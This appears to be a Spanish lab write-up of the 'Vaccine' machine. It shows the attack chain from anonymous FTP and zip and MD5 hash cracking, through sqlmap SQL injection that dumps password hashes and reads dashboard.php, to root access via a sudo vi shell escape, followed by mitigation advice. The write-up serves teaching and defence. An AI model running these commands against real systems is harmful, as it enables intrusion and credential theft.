---
title: "De SQLi a root"
description: "Writeup de la máquina Vaccine: reconocimiento, romper un zip protegido, inyección SQL en un dashboard, acceso por SSH y escalada de privilegios con sudo y vi."
pubDate: 2026-12-06
category: "laboratorios"
draft: false
---

Este writeup documenta el proceso completo sobre la máquina **Vaccine**, realizado en un entorno de laboratorio autorizado. Todas las direcciones IP fueron reemplazadas por un placeholder, y las credenciales aparecen enmascaradas.

## 1. Reconocimiento

Lo primero fue escanear la máquina para ver qué servicios tenía expuestos:

```bash
nmap -sV -sC -Pn 10.10.x.x
```

El resultado mostró tres servicios abiertos:

- **FTP (21):** vsftpd 3.0.3, con login anónimo permitido.
- **SSH (22):** OpenSSH 8.0p1.
- **HTTP (80):** Apache 2.4.41, con un login llamado "MegaCorp Login".

El escaneo de FTP reveló además un archivo llamado `backup.zip`, accesible sin credenciales. Lo descargamos:

```bash
ftp 10.10.x.x
# Usuario: anonymous
ls
get backup.zip
```

## 2. Romper el zip protegido

El archivo estaba cifrado. Para intentar recuperar la contraseña, primero se extrajo el hash con `zip2john` y después se intentó un ataque de diccionario con `john` usando rockyou:

```bash
zip2john backup.zip > zip.hash
john --wordlist=/ruta/a/rockyou.txt zip.hash
```


La contraseña del zip era una de las más comunes del diccionario. Con ella se descomprimieron dos archivos: `index.php` y `style.css`.

Al revisar `index.php` con `grep`, encontramos la lógica del login. El usuario esperado era `admin` y la contraseña se comparaba contra un hash MD5:

```bash
grep -n -i "password\|user\|md5\|hash\|sql" index.php
```

Ese hash también se crackeó con john usando el formato `Raw-MD5`. La contraseña resultó ser una combinación muy común, así que el login quedó expuesto.

## 3. Acceso al dashboard e inyección SQL

Con el usuario `admin` y la contraseña recuperada entramos al panel. La aplicación tenía un buscador de autos, y al probar algunos valores aparecieron errores de base de datos:

```
ERROR: unterminated quoted string at or near "'"
LINE 1: Select * from cars where name ilike '%'%'
```

Ese error indica que el valor ingresado se está metiendo directo en la consulta SQL sin sanitizar. Es un caso típico de inyección SQL.

<img src="/orion-lab/images/admin_vacciner.png" alt="Dashboard del catálogo MegaCorp con el buscador de autos" style="max-width: 100%; width: 520px; height: auto; display: block; margin: 1.5rem auto;" />

Para confirmar la vulnerabilidad usamos sqlmap, indicando el parámetro `search`, la cookie de sesión y el motor de base de datos:

```bash
sqlmap -u "http://10.10.x.x/dashboard.php?search=prueba" \
  --cookie="PHPSESSID=********" -p search --dbms=postgresql --batch
```

sqlmap confirmó varias técnicas de inyección: boolean-based, error-based, stacked queries y time-based. Eso significa que el parámetro es vulnerable de varias formas.

## 4. Extracción de datos

Con la inyección confirmada, listamos los esquemas de la base:

```bash
sqlmap ... --dbs
```

Dentro de `public` estaba la tabla `cars`, con 10 registros de autos. Sin embargo, lo que realmente interesaba eran las credenciales de la base. Con `--passwords` se obtuvo el usuario `postgres` y su hash:

```bash
sqlmap ... --passwords
```

Intentamos crackear ese hash con john usando el formato `postgres`, pero no dio resultado. Después probamos con hashcat en modo 12 (PostgreSQL), también sin éxito.

Como el hash no se podía romper, cambiamos de estrategia: leer directamente el código del dashboard con `--file-read`:

```bash
sqlmap ... --file-read=/var/www/html/dashboard.php
```

En el archivo aparecía la cadena de conexión a la base, con las credenciales del usuario `postgres`:

```php
$conn = pg_connect("host=localhost port=5432 dbname=carsdb user=postgres password=********");
```

## 5. Acceso por SSH

Esa contraseña también servía para entrar por SSH con el usuario `postgres`, lo que indica **reutilización de contraseñas** entre la base de datos y el sistema operativo:

```bash
ssh postgres@10.10.x.x
```

Dentro encontramos un archivo con la **user flag**.

## 6. Escalada de privilegios con sudo y vi

Revisamos qué comandos podía ejecutar el usuario con sudo:

```bash
sudo -l
```

El usuario tenía permiso para ejecutar un editor (`vi`) con privilegios de root sobre un archivo de configuración de PostgreSQL. Esto es un problema, porque los editores de texto pueden lanzar comandos del sistema desde su interior.

```bash
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Dentro de vi, escribimos el comando `:!/bin/bash`. Vi ejecuta la shell indicada, que hereda los privilegios de sudo, y así obtuvimos una terminal de root.

Esta técnica está documentada en [GTFOBins](https://gtfobins.github.io/gtfobins/vi/), un proyecto que reúne binarios comunes de Unix que pueden usarse para escalar privilegios o escapar de restricciones cuando tienen permisos de sudo. Con la shell de root se obtuvo la **root flag**.

## 7. Mitigación

Para evitar este tipo de escalada:

1. **No dar sudo a editores ni intérpretes.** Si un usuario necesita editar un archivo protegido, usar `sudoedit`, que abre una copia del archivo en el editor del usuario y aplica los cambios con privilegios elevados, sin darle una shell de root.
2. **Revisar `/etc/sudoers` con `visudo`**, que valida la sintaxis antes de guardar los cambios.
3. **Aplicar el principio de mínimo privilegio:** solo dar acceso a los comandos que realmente se necesitan, con rutas exactas y sin comodines.
4. **Auditar periódicamente** qué puede ejecutar cada usuario con `sudo -l`.
5. **No reutilizar contraseñas** entre servicios. Si la contraseña de la base estaba en un archivo accesible, también debería estar protegida para el sistema operativo.

## 8. Errores y aprendizajes

Durante el proceso aparecieron varios problemas que vale la pena anotar:

- **Formato del hash de PostgreSQL:** john no reconocía el hash con `--format=postgres`, así que se probó hashcat en modo 12. Tampoco dio resultado, pero obligó a buscar otra vía.
- **Lectura de archivos como vía alternativa:** cuando un hash no se puede romper, leer el código fuente del servidor puede revelar credenciales en texto plano.

## Conclusión

Vaccine combina varios errores comunes: un backup protegido con una contraseña débil, un login con hash MD5, una inyección SQL en el buscador, la reutilización de contraseñas entre la base y el sistema, y un editor con permisos de sudo. Cada paso se puede frenar con controles básicos, y ninguno requiere grandes herramientas. Lo más útil de la práctica fue ver cómo un error pequeño en una capa abre la puerta a todas las demás.
